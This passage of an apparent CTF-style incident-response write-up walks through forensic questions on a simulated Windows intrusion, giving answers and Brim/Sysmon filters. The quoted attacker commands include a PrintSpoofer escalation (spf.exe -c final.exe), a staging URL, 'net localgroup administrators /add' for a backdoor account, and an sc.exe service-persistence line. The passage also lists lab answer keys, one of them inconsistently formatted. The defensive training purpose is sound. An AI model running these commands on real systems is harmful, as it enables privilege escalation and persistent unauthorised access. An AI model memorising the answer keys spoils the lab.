Brim.
Run the Brim query with your C2 domain and port, then open the uid or http.log details to inspect request_body_len / response_body_len spikes command outputs and credential dumps stand out against quiet beacon intervals.
Verification: You can map each decoded C2 round-trip to an approximate timestamp before pivoting to Sysmon.
2. Anchor proxy execution with Process Creation (Event ID 1):
Timeline Explorer.
Filter sysmon.csv for Event Id = 1 around the decoded proxy timestamp to verify the exact Image, CommandLine, ParentImage, and Hashes (SHA256).
Verification: You have the exact unquoted command line and a 64-hex-character SHA256 hash from the same record.
3. Pivot forward for post-tunnel authentication:
Correlation.
Check outbound/loopback connections and subsequent process/logon events right after the tunnel starts to distinguish reconnaissance from credential reuse/lateral movement.
Verification: You can explain both the tunnel mechanism (MITRE T1572 / T1090) and the downstream authentication target.
- Watch for encoding layers inside C2: Sometimes traffic uses one encoding for transport (e.g., hex/base64) and another inside the command output always verify that your decoded text contains readable ASCII before assuming you have the full output.
- Quick anchor:
- "In Task 7, I decode the C2 HTTP streams to recover internal discovery output including exposed credentials and listening ports then pivot to Sysmon Event ID 1 at the matching timestamp to extract the exact reverse SOCKS command, its SHA256 hash, and the tunneling tool. Finally, I inspect the succeeding process and authentication telemetry to identify the service targeted with the harvested credentials."

# Task 8: Privilege Escalation = Exploiting Privileges

## 1. What Is Happening in This Stage?
Now that the attacker has an interactive WinRM session (wsmprovhost.exe -Embedding), they move from low-privilege remote access to Privilege Escalation:
- Immediately inside the WinRM session, the attacker runs whoami /priv to check which Windows token privileges the compromised user (benimaru) holds.
- They download two binaries from the staging server (http://phishteam.xyz/02dcf07/):
  1. spf.exe the privilege escalation exploit tool.
  2. final.exe the elevated Stage 3 C2 payload executed using that tool (spf.exe -c C:\ProgramData\final.exe).
- Primary Data Sources: Sysmon (sysmon.csv in Timeline Explorer) + Packet Capture (capture.pcapng in Brim/Wireshark).

## Step-by-Step Guide to Answering Every Task 8 Question
After discovering the privileges of the current user, the attacker then downloaded another binary to be used for privilege escalation. What is the name and the SHA256 hash of the binary?
Question 1: Name and SHA256 hash of the privilege escalation binary (binary name,SHA256 hash)
- Where to look: In Timeline Explorer (sysmon.csv), filter for Event Id = 1 (Process Creation) and search for spf.exe (already visible in your previous screenshot: "C:\Users\benimaru\Downloads\spf.exe" -c C:\ProgramData\final.exe).
- What to copy: From the Hashes column (inside that same row or Payload Data), copy the 64-character SHA256 hex string after SHA256=.
- Format: spf.exe,<SHA256_HASH>
- **Answer:** `spf.exe,8524FBC0D73E711E69D60C64F1F1B7BEF35C986705880643DD4D5E17779E586D`

<img width="1393" height="848" alt="spf exe " src="https://github.com/user-attachments/assets/396832f7-22c9-48cf-a581-c64a4896624f" />

---

<img width="1391" height="798" alt="hash spf " src="https://github.com/user-attachments/assets/caae93cc-6d31-4a02-89ee-0434e86191ac" />

---

**Note:** It's a bit tricky to spot double-click the cell/link containing the hash values under Payload Data 3 to view and copy the correct SHA256 hash.

Based on the SHA256 hash of the binary, what is the name of the tool used?
Question 2: Name of the tool used based on the SHA256 hash (lowercase)
- How to identify it: Paste the spf.exe SHA256 hash into VirusTotal or recognize the -c flag + spf.exe naming convention.
- In Windows privilege escalation, spf stands for PrintSpoofer (often renamed to spf.exe by attackers; -c specifies the command/binary to execute as NT AUTHORITY\SYSTEM).
- Format: Answer in lowercase
- **Answer:** `printspoofer`

<img width="1820" height="885" alt="tool print spoofer " src="https://github.com/user-attachments/assets/4b13a2b1-872f-484b-a547-612dca27552d" />

---

**PrintSpoofer** is an open-source Windows privilege escalation tool that abuses the SeImpersonatePrivilege token privilege to elevate a low-privilege account (such as a service account or a user with that privilege enabled) to NT AUTHORITY\SYSTEM.
- How it works: It abuses the Windows Print Spooler service (the "printer bug") to coerce the SYSTEM account into authenticating to a named pipe controlled by the attacker, then impersonates that SYSTEM token to execute a chosen binary or command (for example, spf.exe -c C:\ProgramData\final.exe).
- Why attackers use it: It is lightweight, reliable on many Windows 10 and Server 2016/2019 builds, and gives instant SYSTEM-level execution without needing a kernel exploit.
- SOC/DFIR indicator: Look for whoami /priv showing SeImpersonatePrivilege enabled, followed by suspicious binaries launched with flags like -c or -i in Sysmon Event ID 1.

The tool exploits a specific privilege owned by the user. What is the name of the privilege?
Question 3: Name of the exploited Windows privilege
- What PrintSpoofer exploits: It abuses the SeImpersonatePrivilege token privilege (commonly enabled on service accounts and certain privileged users) to impersonate a SYSTEM named-pipe token and launch a process as NT AUTHORITY\SYSTEM.
- How to verify in your lab: Check the output of whoami /priv in the decoded traffic (or capture.pcapng) to confirm SeImpersonatePrivilege is listed as Enabled.
- **Answer:** `SeImpersonatePrivilege`

---

Then, the attacker executed the tool with another binary to establish a c2 connection. What is the name of the binary?
Question 4: Name of the second binary executed with the tool to establish a C2 connection
- From the previous question when we filtered spf.exe wee saw it "C:\Users\benimaru\Downloads\spf.exe" -c C:\ProgramData\final.exe
- **Answer:** `final.exe`

<img width="1395" height="768" alt="final exe " src="https://github.com/user-attachments/assets/a86cd480-adb7-4ebc-a3b4-d47b881d9037" />

---

The binary connects to a different port from the first c2 connection. What is the port used?
Question 5: Port used by final.exe for its C2 connection (different from the first C2)
- Where to look:
  - In Timeline Explorer (sysmon.csv), filter final.exe where contains final.exe, and read the DestinationPort.
  - Open in Brim filter : _path=="conn" http id.resp_h 167.71.222.162
  - **Answer:** `8080`

<img width="1393" height="890" alt="final ip destionation " src="https://github.com/user-attachments/assets/9d6ed630-9cfa-4698-834a-39dbaf1dca89" />

--- 

<img width="1386" height="875" alt="8080" src="https://github.com/user-attachments/assets/623912a3-7211-4208-9d9c-3641e111321b" />


---
Copy destination IP from Timline Explorer
Open Brim Filter : _path=="conn" http id.resp_h 167.71.222.162

## Real-World SOC / DFIR Tips & Extra Context
- Why whoami /priv + C:\ProgramData\ is a huge red flag:
  - Attackers check whoami /priv specifically to hunt for SeImpersonatePrivilege, SeAssignPrimaryTokenPrivilege, or SeDebugPrivilege.
  - Dropping the elevated payload into C:\ProgramData\ (world-writable by default on many Windows setups) keeps it out of the user's personal Downloads folder and makes it easy for both the user and SYSTEM to access.
- MITRE ATT&CK Mapping:
  - T1033 = System Owner/User Discovery (whoami /priv)
  - T1134.001 = Access Token Manipulation: Token Impersonation/Theft (PrintSpoofer abusing SeImpersonatePrivilege)
  - T1105 = Ingress Tool Transfer (iwr downloading spf.exe and final.exe)
- Quick anchor:
- Oral Assessment Ready Answer (English):
- "After gaining a WinRM session (wsmprovhost.exe), the attacker ran whoami /priv to enumerate token privileges and downloaded spf.exe alongside final.exe from the staging server. By executing spf.exe -c C:\ProgramData\final.exe, they used PrintSpoofer to abuse SeImpersonatePrivilege and launch the Stage 3 C2 binary (final.exe) with elevated SYSTEM privileges, which I then correlate with Sysmon Event ID 3 to identify the new C2 port."

# Task 9: Actions on Objective = Fully-owned Machine

## 1. What Is Happening in This Final Stage?
Having escalated to NT AUTHORITY\SYSTEM using PrintSpoofer (spf.exe -c C:\ProgramData\final.exe), the attacker now executes Actions on Objectives and establishes long-term persistence:
- Every malicious process spawned from this point onward runs under the NT AUTHORITY\SYSTEM context, blending in with legitimate Windows system activity.
- Key Pivot: Follow all child processes spawned by final.exe in Sysmon, inspect the new C2 traffic in Brim, and correlate account/group changes in Windows Event Logs (windows.csv).
- Primary Data Sources: Packet Capture (capture.pcapng), Sysmon (sysmon.csv), and Windows Event Logs (windows.csv).
- Brim Filter (from the cheatsheet): Plaintext
- _path=="http" "<replace domain>" id.resp_p==<replace port> | cut ts, host, id.resp_p, uri | sort ts

## Step-by-Step Guide to Answering Every Task 9 Question
Upon achieving SYSTEM access, the attacker then created two users. What are the account names?
Format: Answer in alphabetical order - comma delimited
Question 1: Two user accounts created by the attacker (account1,account2 in alphabetical order)
- Where to look:
  - In Timeline Explorer (sysmon.csv), you can type /add in Explorer Info and you will see add users !
  - Alternatively, open windows.csv and filter Event ID = 4720 (A user account was created) to read the TargetUserName.
  - Format tip: Enter both usernames in alphabetical order, comma-delimited with no spaces (e.g., alice,bob).
  - **Answer:** `shion,shuna`

<img width="1390" height="730" alt="users add " src="https://github.com/user-attachments/assets/50eb7387-7747-4e1d-b134-83350f867fbf" />

---

Prior to the successful creation of the accounts, the attacker executed commands that failed in the creation attempt. What is the missing option that made the attempt fail?
Question 2: Missing option that made the initial account-creation commands fail
- What happened: Attackers often run net user <username> <password> and forget the flag required to actually create the account rather than query/modify it.
- Where to verify: Check the failed commands immediately preceding the successful creations in Sysmon Event ID 1 or the decoded C2 HTTP responses in Brim you will see the command missing /add.
- I filtered in Brim fail and in Executable Info see /add
- **Answer:** `/add`

<img width="1393" height="583" alt="fail add" src="https://github.com/user-attachments/assets/35356392-998d-43bf-a2f3-1de61af701e0" />

---

Based on windows event logs, the accounts were successfully created. What is the event ID that indicates the account creation activity?
Question 3: Windows Event ID indicating successful user account creation
- Standard Windows Security Event ID: 4720 (A user account was created).
- **Answer:** `4720`

The attacker added one of the accounts in the local administrator's group. What is the command used by the attacker?
Question 4: Command used to add one of the accounts to the local Administrators group
- Where to look: In sysmon.csv (Event Id = 1), look right after the net user ... /add commands for net localgroup administrators <username> /add (or net1).
- Copy the exact command line from your log.
- **Answer:** `localgroup administrators /add shion`

<img width="1374" height="807" alt="localgroup command add" src="https://github.com/user-attachments/assets/62a13213-3d7e-45aa-aacb-7949a130b349" />

---

Based on windows event logs, the account was successfully added to a sensitive group. What is the event ID that indicates the addition to a sensitive local group?

### Question 5: Windows Event ID indicating addition to a sensitive local group
- Standard Windows Security Event ID: 4732 (A member was added to a security-enabled local group  such as the local Administrators group).
- **Answer:** `4732`

---

After the account creation, the attacker executed a technique to establish persistent administrative access. What is the command executed by the attacker to achieve this?
Format: Remove the double quotes from the log.

### Question 6: Persistence command executed after account creation (remove double quotes)
- Where to look: Stay in sysmon.csv (Event Id = 1) right after the net localgroup command (or inspect the decoded C2 stream for the final tasking executed by final.exe).
- Look for classic Windows administrative persistence mechanisms, such as:
  - Scheduled Task (schtasks /create ...)
  - Registry Run Key (reg add ...)
  - Windows Service (sc create ...)
  - Enabling RDP / Firewall rule / Startup script
  - I have found in Filter field type final.exe and scroll down you will see in Executable Info :
  - C:\Windows\system32\sc.exe" \\TEMPEST create TempestUpdate binpath= C:\ProgramData\final.exe start= auto
  - double click and copy without qoutes!
  - Answer: C:\Windows\system32\sc.exe" \\TEMPEST create TempestUpdate binpath= C:\ProgramData\final.exe start= auto
- Format tip: Copy the exact CommandLine value and remove all double quotes (").
- **Answer:** `C:\Windows\system32\sc.exe" \\TEMPEST create TempestUpdate binpath= C:\ProgramData\final.exe start= auto`

<img width="1387" height="855" alt="final presistence command " src="https://github.com/user-attachments/assets/5643c652-009a-4ebf-8b7d-e2ea7fd9b074" />
  
---

## Real-World SOC / DFIR Tips & Extra Context
- Why net.exe spawns net1.exe: On Windows, when someone runs net user ... /add, net.exe silently spawns net1.exe to do the actual work. If you only filter for net.exe, you might miss obfuscated calls where attackers invoke net1.exe directly to evade basic rules.
- Core Windows Security Event IDs for Persistence & Account Manipulation:
  - 4720 = User account created
  - 4732 = Member added to a security-enabled local group (e.g., Administrators)
  - 4728 = Member added to a security-enabled global group (AD environments)
  - 4698 = A scheduled task was created (often correlated with schtasks.exe)
- Quick  anchor:
- "Once final.exe achieved NT AUTHORITY\SYSTEM, I tracked its child processes in Sysmon Event ID 1 and correlated them with Windows Security logs. The attacker initially failed to create backdoor accounts because the /add switch was omitted, then succeeded—generating Event ID 4720. Next, they added one account to the local Administrators group, logged as Event ID 4732, and executed a follow-up persistence command to retain administrative access."
